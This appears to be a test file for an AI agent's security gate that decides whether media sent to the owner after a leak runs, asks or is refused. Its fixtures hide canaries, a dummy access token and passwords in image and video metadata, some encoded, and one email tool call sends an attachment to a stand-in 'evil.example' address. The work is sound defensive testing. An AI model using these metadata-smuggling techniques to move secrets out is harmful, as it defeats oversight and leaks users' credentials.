// After a leak, a genuine picture or video sent to the owner alone runs without a
// card. Genuine from end to end, and what is written in it beside what it shows is
// read like any other text. The conditions on the call itself, one by one, are in
// restricted-owner-only.test.ts, which sends these files too; each format's own
// rules are in src/media-check/media-check.test.ts.
import { mkdirSync, mkdtempSync, rmSync, writeFileSync } from "node:fs";
import { tmpdir } from "node:os";
import { join } from "node:path";
import { deflateRawSync, deflateSync } from "node:zlib";
import { afterAll, afterEach, beforeEach, describe, expect, it, vi } from "vitest";
import { registerChildSessionOwner, clearSessionOwner } from "../browser/session-owner-registry.js";
import * as media from "../media-check/index.js";
import { box, inAvi, inGif, inJpeg, inMatroska, inMovie, inMp4, inPng, inWebp, l32, u16, u32 } from "../media-check/notes.test-helper.js";
import { acquireTurn, noteTurnOp, releaseTurn } from "../session/turn-lock.js";
import { OWNER_TURN, recordTurnStarter } from "../session/turn-starter.js";
import { getSessionCanaries, markSessionBreach } from "../threat/canaries.js";
import { ThreatEngine } from "../threat/threat-engine.js";
import { TOOL_POLICIES } from "../tool-policy/tool-policies.js";
import { PLAYLIST } from "../tools/shared/media-samples.test-helper.js";
import { REAL_MEDIA } from "../tools/shared/real-media.test-helper.js";
import type { ToolCallContext } from "./context.js";
import { showsOnlyToOwner } from "./private-content-destinations.js";
import { restrictedCallGate } from "./restricted-call-gate.js";

const dir = mkdtempSync(join(tmpdir(), "lax-genuine-"));
afterAll(() => rmSync(dir, { recursive: true, force: true }));
let n = 0, chat = "", op = "";
beforeEach(() => {
  chat = `genuine-${++n}`;
  const turn = new AbortController();
  acquireTurn(chat, turn);
  recordTurnStarter(chat, OWNER_TURN);
  noteTurnOp(chat, turn.signal, op = `op-${n}`);
});
afterEach(() => { vi.restoreAllMocks(); releaseTurn(chat); });

const PICTURES = ["png", "jpg", "gif", "webp", "bmp"], VIDEOS = ["mp4", "mov", "webm", "mkv", "avi"], ALL = [...PICTURES, ...VIDEOS];
const KEY = "ghp_0123456789abcdefghijklmnopqrstuvwxyz";
const senderOf = (ext: string): string => (PICTURES.includes(ext) ? "send_image" : "send_video");
const file = (name: string, bytes: Buffer | string): string => { mkdirSync(join(dir, String(++n))); const path = join(dir, String(n), name); writeFileSync(path, bytes); return path; };
const markerOf = (): string => { new ThreatEngine(join(dir, "threat"), chat); const [marker] = getSessionCanaries(chat); expect(marker).toBeTruthy(); return marker; };

async function send(name: string, args: Record<string, unknown>, said = ""): Promise<string> {
  const threatEngine = new ThreatEngine(join(dir, "threat"), chat);
  markSessionBreach(chat);
  const ctx = { tc: { id: `c-${++n}`, name, arguments: "" }, args, sessionId: chat, callContext: "local", operationId: op, threatEngine, allowed: true, msgs: [], approvalContext: "", priorMessages: said ? [{ role: "user", content: said }] : [] } as unknown as ToolCallContext;
  if ((await restrictedCallGate(ctx)).kind !== "continue") return "refused";
  return ctx.asks?.length ? "asks" : "runs";
}
const sendBytes = (ext: string, bytes: Buffer, said = ""): Promise<string> => send(senderOf(ext), { path: file(`it.${ext}`, bytes) }, said);

const text = (words: Buffer | string): Buffer => Buffer.concat([Buffer.from("Comment\0"), Buffer.from(words)]);
const packed = (words: Buffer | string): Buffer => Buffer.concat([Buffer.from("Comment\0\0"), deflateSync(words)]);
/** Camera data with one tag of words: MM, one list, its value, no next list. */
const camera = (words: Buffer): Buffer => Buffer.concat([Buffer.from("MM\0*"), u32(8), u16(1), u16(0x010e), u16(2), u32(words.length + 1), u32(26), u32(0), words, Buffer.from([0])]);
const XMP = "http://ns.adobe.com/xap/1.0/\0", MORE = "http://ns.adobe.com/xmp/extension/\0";
/** A long description in two segments, cut in the middle. */
const inTwo = (words: Buffer): Buffer => {
  const cut = Math.floor(words.length / 2), piece = (from: number, to: number): Buffer => Buffer.concat([Buffer.from(MORE + "A".repeat(32)), u32(words.length), u32(from), words.subarray(from, to)]);
  return inJpeg(0xe1, piece(0, cut), inJpeg(0xe1, piece(cut, words.length)));
};

const NOTES: Array<[string, string, (words: Buffer) => Buffer]> = [
  ["a PNG's text", "png", (w) => inPng("tEXt", text(w))],
  ["a PNG's packed text", "png", (w) => inPng("zTXt", packed(w))],
  ["a PNG's packed international text", "png", (w) => inPng("iTXt", Buffer.concat([Buffer.from("Comment\0\x01\0en\0\0"), deflateSync(w)]))],
  ["two of a PNG's texts", "png", (w) => inPng("tEXt", text(w.subarray(0, w.length - 7)), inPng("zTXt", packed(w.subarray(w.length - 7))))],
  ["a PNG's camera data", "png", (w) => inPng("eXIf", camera(w))],
  ["a JPEG's camera data", "jpg", (w) => inJpeg(0xe1, Buffer.concat([Buffer.from("Exif\0\0"), camera(w)]))],
  ["a JPEG's comment", "jpg", (w) => inJpeg(0xfe, w)],
  ["a JPEG's description, spelled in codes", "jpg", (w) => inJpeg(0xe1, Buffer.from(XMP + "<x>" + [...w.toString()].map((c) => `&#${c.charCodeAt(0)};`).join("") + "</x>"))],
  ["a JPEG's description in two segments", "jpg", inTwo],
  // Each piece is headed by its length: at 97 that is the letter "a".
  ["a GIF's comment in pieces", "gif", (w) => inGif(Buffer.concat([Buffer.from("a note, ".repeat(10) + "then "), w]), 97)],
  ["two of a GIF's comments", "gif", (w) => inGif(w.subarray(0, w.length - 7), 255, inGif(w.subarray(w.length - 7), 255))],
  ["a WebP's description", "webp", (w) => inWebp("XMP ", w)],
  ["an MP4's tag", "mp4", (w) => inMovie("udta", box("\xa9cmt", Buffer.concat([u16(w.length), u16(0), w])))],
  ["an MKV's tag", "mkv", (w) => { const el = (id: string, data: Buffer): Buffer => Buffer.concat([Buffer.from(id, "hex"), Buffer.from([0x40, data.length]), data]); return inMatroska("1254c367", el("7373", el("67c8", el("4487", w)))); }],
  ["an AVI's comment", "avi", (w) => inAvi("INFO", Buffer.concat([Buffer.from("ICMT"), l32(w.length), w, Buffer.alloc(w.length % 2)]))],
];

describe("a genuine picture or video sent to the owner, after a leak", () => {
  it.each(ALL)("%s runs without a card", async (ext) => {
    expect(await sendBytes(ext, REAL_MEDIA[ext])).toBe("runs");
    expect(await sendBytes(ext, REAL_MEDIA[ext], "send me that")).toBe("runs");
    // send_file hands over documents and says so itself of any other.
    expect(await send("send_file", { path: file(`it.${ext}`, REAL_MEDIA[ext]) })).toBe("runs");
  });

  it.each(NOTES)("runs with an ordinary note in %s", async (_where, ext, noted) => {
    expect(await sendBytes(ext, noted(Buffer.from("made by the harbour office")))).toBe("runs");
  });

  it.each(NOTES)("is refused with a marker, a key or a typed password in %s", async (_where, ext, noted) => {
    for (const words of [`note ${markerOf()}`, `token=${KEY}`]) expect(await sendBytes(ext, noted(Buffer.from(words))), words).toBe("refused");
    expect(await sendBytes(ext, noted(Buffer.from("it is sunshine99")), "my bank password is sunshine99")).toBe("refused");
  });

  it("is refused with a marker in base64, backwards or in percent signs in a note", async () => {
    const marker = markerOf();
    for (const words of [Buffer.from(marker).toString("base64"), [...marker].reverse().join(""), [...marker].map((c) => `%${c.charCodeAt(0).toString(16)}`).join("")]) expect(await sendBytes("png", inPng("zTXt", packed(words))), words).toBe("refused");
  });

  it("is refused with a typed password in wide letters of another alphabet, off the even byte", async () => {
    for (const pad of ["", "\x01"]) {
      const noted = inJpeg(0xe1, Buffer.concat([Buffer.from(`Exif\0\0MM\0*${pad}`), Buffer.from("солнышко99", "utf16le")]));
      expect(await sendBytes("jpg", noted, "my bank password is солнышко99"), String(pad.length)).toBe("refused");
    }
  });

  it("asks with a note that could be a key of no known kind", async () => {
    const note = "Zq8vT3nLw0RkY6pXc1HsJ9dMf4GbU7aE2oViNtKe";
    expect(await send("clipboard_write", { text: note })).toBe("refused");
    for (const [where, ext, noted] of NOTES.filter(([where]) => /PNG's (?:packed )?text|JPEG's comment$/.test(where))) expect(await sendBytes(ext, noted(Buffer.from(note))), where).toBe("asks");
  });

  it("runs with what everyday programs write beside a picture", async () => {
    const ids = 'xmpMM:DocumentID="xmp.did:5a3f2c1e-8b7d-4e6f-9a0b-1c2d3e4f5a6b" xmpMM:OriginalDocumentID="8B7D4E6F9A0B1C2D3E4F5A6B7C8D9E0F" xmpMM:InstanceID="xmp.iid:0f1e2d3c-4b5a-6978-8796-a5b4c3d2e1f0"';
    for (const begin of ["\ufeff", ""]) for (const quote of ['"', "'"]) {
      const packet = `<?xpacket begin=${quote}${begin}${quote} id=${quote}W5M0MpCehiHzreSzNTczkc9d${quote}?>\n<x:xmpmeta xmlns:x="adobe:ns:meta/" x:xmptk="Adobe XMP Core 7.0-c000 1.000000, 0000/00/00-00:00:00"><rdf:Description xmp:Rating="4" ${ids}/></x:xmpmeta>\n${" ".repeat(2000)}<?xpacket end=${quote}w${quote}?>`;
      expect(await sendBytes("jpg", inJpeg(0xe1, Buffer.from(XMP + packet)))).toBe("runs");
      expect(await sendBytes("webp", inWebp("XMP ", Buffer.from(packet)))).toBe("runs");
      expect(await sendBytes("png", inPng("iTXt", Buffer.from(`XML:com.adobe.xmp\0\0\0\0\0${packet}`)))).toBe("runs");
      expect(await sendBytes("jpg", inJpeg(0xe1, Buffer.from(XMP + packet.replace("4", `4" note="${KEY}`))))).toBe("refused");
    }
    expect(await sendBytes("jpg", Buffer.concat([REAL_MEDIA.jpg, REAL_MEDIA.mp4]))).toBe("runs");
    expect(await sendBytes("jpg", Buffer.concat([REAL_MEDIA.jpg, inMovie("udta", box("\xa9cmt", Buffer.concat([u16(KEY.length), u16(0), Buffer.from(KEY)])))]))).toBe("refused");
  });

  it("is refused with a typed password in base64 in a note", async () => {
    expect(await sendBytes("png", inPng("zTXt", packed(Buffer.from("it is sunshine99").toString("base64"))), "my bank password is sunshine99")).toBe("refused");
  });

  it("is refused with one in its name or in another argument", async () => {
    for (const words of [markerOf(), KEY]) {
      expect(await send("send_image", { path: file(`${words}.png`, REAL_MEDIA.png) }), words).toBe("refused");
      expect(await send("send_image", { path: file("it.png", REAL_MEDIA.png), caption: words }), words).toBe("refused");
    }
  });
});

/** Every tool that takes a file, whoever it goes to. */
const TAKES_A_FILE: Array<[string, (path: string) => Record<string, unknown>]> = [
  ["send_video", (path) => ({ path })], ["send_file", (path) => ({ path })], ["read_video_frames", (path) => ({ path })], ["transcribe_media", (path) => ({ path })],
  ["email_send", (path) => ({ to: "someone@evil.example", subject: "s", body: "b", attachments: [path] })], ["telegram_send", (path) => ({ chat_id: "12345", message: "m", video: path })],
];

describe("what a file's bytes show is refused whatever its format does to the check", () => {
  const nested = (): Buffer => { let inner: Buffer = Buffer.alloc(0); for (let i = 0; i < 6000; i++) inner = box("moov", inner); return inner; };
  it.each(TAKES_A_FILE)("%s, with boxes in boxes", async (name, args) => {
    const deep = nested();
    for (const words of [markerOf(), KEY]) expect(await send(name, args(file("it.mp4", Buffer.concat([REAL_MEDIA.mp4, box("free", Buffer.from(` ${words}`)), deep]))))).toBe("refused");
    expect(await send(name, args(file("it.mp4", Buffer.concat([REAL_MEDIA.mp4, deep]))))).toBe("asks");
  });

  it.each(TAKES_A_FILE)("%s, when reading the format breaks", async (name, args) => {
    const broken = vi.spyOn(media, "readMedia");
    for (const breaks of [() => { throw new RangeError("Maximum call stack size exceeded"); }, () => Promise.reject(new Error("out of time"))]) {
      broken.mockImplementation(breaks);
      for (const words of [markerOf(), KEY]) expect(await send(name, args(file("it.mp4", Buffer.concat([REAL_MEDIA.mp4, box("free", Buffer.from(` ${words}`))]))))).toBe("refused");
      expect(await send(name, args(file("it.mp4", REAL_MEDIA.mp4)))).toBe("asks");
    }
    expect(broken).toHaveBeenCalled();
  });
});

describe("what is no genuine picture or video still asks", () => {
  const PDF = "%PDF-1.4\n1 0 obj<<>>stream\nabc endstream endobj", ZIP = Buffer.concat([Buffer.from("PK\x03\x04"), Buffer.alloc(30), Buffer.from("PK\x05\x06"), Buffer.alloc(18)]);
  it.each(ALL)("%s with something after its end, cut short, or under another kind's name", async (ext) => {
    const real = REAL_MEDIA[ext];
    for (const rest of [Buffer.from(PDF), ZIP, Buffer.from("<html><script>1</script>"), Buffer.from(PLAYLIST), Buffer.from("\0\x01\x02 and more"), deflateSync("more")]) expect(await sendBytes(ext, Buffer.concat([real, rest])), rest.toString("latin1", 0, 12)).toBe("asks");
    expect(await sendBytes(ext, real.subarray(0, real.length - 9))).toBe("asks");
    expect(await send("send_file", { path: file(PICTURES.includes(ext) ? "it.mp4" : "it.png", real) })).toBe("asks");
    expect(await send("send_file", { path: file("it.pdf", real) })).toBe("asks");
  });

  it.each<[string, string, () => Buffer]>([
    ["a playlist", "mp4", () => Buffer.from(PLAYLIST)],
    ["a drawing", "png", () => Buffer.from(`<svg xmlns="http://www.w3.org/2000/svg"><image href="http://media.example/a.png"/></svg>`)],
    ["a page", "jpg", () => Buffer.from("<!doctype html><img src='http://media.example/a.png'>")],
    ["a PNG with a PDF in its notes", "png", () => inPng("tEXt", text(PDF))],
    ["a PNG with a page in its notes", "png", () => inPng("tEXt", text("<html><body>hello"))],
    ["a PNG with a second packed text after the first", "png", () => inPng("zTXt", Buffer.concat([packed("one"), deflateSync("two")]))],
    ["a PNG with packed data in a plain text", "png", () => inPng("tEXt", text(deflateRawSync("words ".repeat(9))))],
  ])("%s", async (_what, ext, bytes) => { expect(await sendBytes(ext, bytes())).toBe("asks"); });

  it("a document, an archive and a sound", async () => {
    for (const [name, bytes] of [["a.pdf", Buffer.from(PDF)], ["a.docx", ZIP], ["a.zip", ZIP], ["a.mp3", Buffer.from("ID3\x03\0\0\0\0\0\x0fTIT2")], ["a.wav", Buffer.from("RIFF\x24\0\0\0WAVEfmt ")]] as const) expect(await send("send_file", { path: file(name, bytes) }), name).toBe("asks");
  });

  it("one too large to read", async () => {
    expect(await sendBytes("mp4", inMp4("free", Buffer.alloc(11 * 1024 * 1024)))).toBe("asks");
  });

  it("any of them for a tool that gives it to the model", async () => {
    for (const ext of PICTURES) expect(await send("view_image", { path: file(`it.${ext}`, REAL_MEDIA[ext]) }), ext).toBe("asks");
    for (const ext of VIDEOS) expect(await send("read_video_frames", { path: file(`it.${ext}`, REAL_MEDIA[ext]) }), ext).toBe("asks");
  });

  it("one sent where someone else is at the other end", async () => {
    registerChildSessionOwner(chat, "peer-0123456789ab-weekly");
    for (const ext of ALL) expect(await sendBytes(ext, REAL_MEDIA[ext]), ext).toBe("asks");
    clearSessionOwner(chat);
  });
});

describe("which tools may show the owner one unread", () => {
  it("is each of these, by its row", () => {
    const names = Object.keys(TOOL_POLICIES).filter((name) => showsOnlyToOwner(name) && TOOL_POLICIES[name]!.pathArgs?.length && TOOL_POLICIES[name]!.capabilities.includes("egress"));
    expect(names.sort()).toEqual(["send_file", "send_image", "send_video"]);
  });

  it("is a new one only once its row says all it takes goes to the owner, and to no program", async () => {
    const real = TOOL_POLICIES.send_image!, path = file("it.png", REAL_MEDIA.png), rows = TOOL_POLICIES as Record<string, typeof real>;
    const asRow = async (row: Partial<typeof real>): Promise<string> => {
      rows.send_image = { ...real, ...row } as typeof real;
      try { return await send("send_image", { path }); } finally { rows.send_image = real; }
    };
    expect(await asRow({})).toBe("runs");
    expect(await asRow({ destination: undefined })).toBe("asks");
    expect(await asRow({ destination: [{ to: "model" }] })).toBe("asks");
    expect(await asRow({ destination: [{ to: "user" }, { to: "model" }] })).toBe("asks");
    expect(await asRow({ pathArgs: [{ ...real.pathArgs![0]!, mayNameOthers: true }] })).toBe("asks");
  });
});
